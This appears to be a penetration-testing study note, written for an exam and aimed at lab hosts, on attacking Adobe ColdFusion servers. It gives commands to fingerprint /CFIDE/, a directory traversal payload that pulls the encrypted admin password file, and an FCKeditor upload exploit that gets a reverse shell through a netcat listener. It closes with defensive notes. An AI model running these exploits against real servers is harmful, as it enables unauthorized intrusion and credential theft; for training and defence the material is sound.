# ❄️ Cold-Fusion
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ APPS_HUB]]

> [!TLDR]
> **WHEN:** Encountering Java-based enterprise web applications with `.cfm`/`.cfc` extensions, or services listening on default ColdFusion ports (8500, 5500).
>
> **FLOW:** PORT SCAN → IDENTIFY `/CFIDE/` → EXPLOIT DIR TRAVERSAL (CVE-2010-2861) OR FCKEDITOR RCE (CVE-2009-2265) → SYSTEM
>
> **PRIMARY CHECKS:** `nmap -p 8500,5500`, `/CFIDE/administrator/`, `searchsploit coldfusion`, `password.properties`
>
> **GOAL:** Achieve unauthenticated Remote Code Execution (RCE) or extract encrypted administrative credentials via directory traversal to compromise the underlying host.

---

## 🎯 OBJECTIVE

Systematically discover and exploit Adobe ColdFusion servers. Due to their enterprise nature, these servers often run with high privileges and contain sensitive configuration data. Exploitation typically revolves around abusing the `/CFIDE/` administrative interface or leveraging well-documented historical vulnerabilities in default installations.

---

# 🔎 01 — DISCOVERY

## Automated

```bash
# Comprehensive port and service scanning
nmap -p- -sV -sC --open 172.16.5.25

# Look for ColdFusion-specific ports:
# 8500/tcp - SSL / Server communication
# 5500/tcp - Server Monitor (Remote administration)
# 80/443/tcp - Standard HTTP/HTTPS (may proxy to CF)
```

## Manual

### Fingerprinting & Path Discovery

```bash
# Check for ColdFusion file extensions
curl -I http://172.16.5.25/index.cfm
curl -I http://172.16.5.25/Application.cfm

# Probe default ColdFusion directories
curl -I http://172.16.5.25:8500/CFIDE/
curl -I http://172.16.5.25:8500/CFIDE/administrator/
curl -I http://172.16.5.25:8500/cfdocs/

# Check HTTP Headers for ColdFusion signatures
curl -I http://172.16.5.25:8500/ | grep -i "coldfusion\|x-powered-by"
```

> [!CHECK]  
> **Look for:**
> - HTTP responses containing `Server: ColdFusion` or `X-Powered-By: ColdFusion`.
> - ColdFusion-specific error pages mentioning CFML tags or stack traces.
> - Accessible `/CFIDE/` directories, which house the administrator interface and vulnerable scripts.

---

# 🧭 02 — DECISION TREE

```text
                     COLDFUSION IDENTIFIED
                          │
                          ▼
                 Is /CFIDE/administrator/ accessible?
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              Check Default   Scan for Known CVEs
              Creds (admin:)  (CVE-2010-2861, CVE-2009-2265)
                    │           │
                    ▼           ▼
              Admin Access?   Vulnerable Version?
                    │           │
                   YES         YES
                    │           │
                    ▼           ▼
              Upload CFM      Extract password.properties
              Web Shell       OR Execute Unauth RCE
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — Directory Traversal (CVE-2010-2861)

> [!WHEN]  
> The ColdFusion version is vulnerable (e.g., ColdFusion 8, 9), allowing access to sensitive configuration files without authentication.

### EXPLOIT
```bash
# 1. Download the directory traversal exploit
searchsploit -m multiple/remote/14641.py

# 2. Extract the encrypted password.properties file
python2 14641.py 172.16.5.25 8500 "../../../../../../../../ColdFusion8/lib/password.properties"

# Alternative manual traversal (if script fails but vuln exists)
curl "http://172.16.5.25:8500/CFIDE/administrator/settings/mappings.cfm?locale=../../../../../../../../lib/password.properties%00en"
```
*💡 Pro-Tip: The extracted `password.properties` file contains the encrypted administrator password, which can be decrypted using tools like `cfdecode` or online ColdFusion password decryptors.*

---

## Attack Vector 2 — Unauthenticated RCE (CVE-2009-2265)

> [!WHEN]  
> The target is running a vulnerable ColdFusion 8 or 9 instance with the default FCKeditor component exposed.

### EXPLOIT
```bash
# 1. Download the RCE exploit
searchsploit -m cfm/webapps/50057.py

# 2. Configure the script variables (edit 50057.py):
# lhost = '172.16.5.200'
# lport = 4444
# rhost = '172.16.5.25'
# rport = 8500

# 3. Start netcat listener
nc -lvnp 4444

# 4. Execute the exploit to upload a JSP shell and trigger it
python3 50057.py
```

---

# 🧪 04 — VERIFICATION

After exploitation:

```bash
# Verify RCE context (via JSP shell or CVE-2009-2265)
whoami
# Expected: arctic\tolis (or similar service account)

# Verify credential extraction
cat password.properties
# Expected: Encrypted password string (e.g., {encrypted}...)
```

> [!SUCCESS]  
> Command execution is confirmed, or the encrypted administrative password is successfully retrieved for offline cracking/decryption.

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> ColdFusion servers are often critical enterprise infrastructure. Avoid destructive actions.

### Action
- Delete any uploaded JSP or CFM web shells from the `/CFIDE/scripts/` or webroot directories.
- Restore any modified configuration files if they were altered during testing.

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
COLDFUSION ATTACK CHAIN
│
├── 1. Identify: Nmap (8500, 5500), .cfm/.cfc extensions, /CFIDE/
├── 2. Enumerate: Check /CFIDE/administrator/ for version info
├── 3. Exploit Path A: CVE-2010-2861 → Extract password.properties
├── 4. Exploit Path B: CVE-2009-2265 → FCKeditor JSP Upload → RCE
└── 5. Post-Exploit: Decrypt admin password or escalate from service account
```

---

# ⚡ 07 — QUICK REFERENCE

| Goal | Command / Payload |
|---|---|
| Default Ports | `8500` (SSL/Admin), `5500` (Server Monitor) |
| Key Directories | `/CFIDE/`, `/CFIDE/administrator/`, `/cfdocs/` |
| File Extensions | `.cfm`, `.cfc`, `.cfml` |
| Dir Traversal Exploit | `python2 14641.py 172.16.5.25 8500 "../../../../lib/password.properties"` |
| RCE Exploit | `python3 50057.py` (FCKeditor JSP upload) |
| Password Decryption | Use `cfdecode` or online ColdFusion hash decryptors |

---

# 🛡️ 08 — DEFENSIVE NOTES

| Attack Vector | Detection | Mitigation |
|---|---|---|
| Directory Traversal | WAF alerts on `../` sequences in URL parameters | Apply Adobe security patches; restrict access to `/CFIDE/` by IP. |
| FCKeditor RCE | Unexpected `.jsp` file creation in `/CFIDE/scripts/` | Remove or restrict the FCKeditor component; apply latest patches. |
| Default Credentials | Failed login attempts to `/CFIDE/administrator/` | Enforce strong, unique passwords; disable the admin interface if unused. |

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **ColdFusion is a legacy enterprise target.** Its default installations are notoriously fragile, often exposing the `/CFIDE/` administrative interface to the internet with weak or default credentials. Even if patched, the `password.properties` file remains a high-value target for offline decryption, granting full control over the ColdFusion server.

> [!TLDR]  
> **1. Find Port 8500 / `.cfm` → 2. Locate `/CFIDE/` → 3. Exploit Dir Traversal for `password.properties` OR FCKeditor RCE → 4. Decrypt/Admin Access.**

---

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ APPS_HUB]]  ·  Manual home → [[README]]

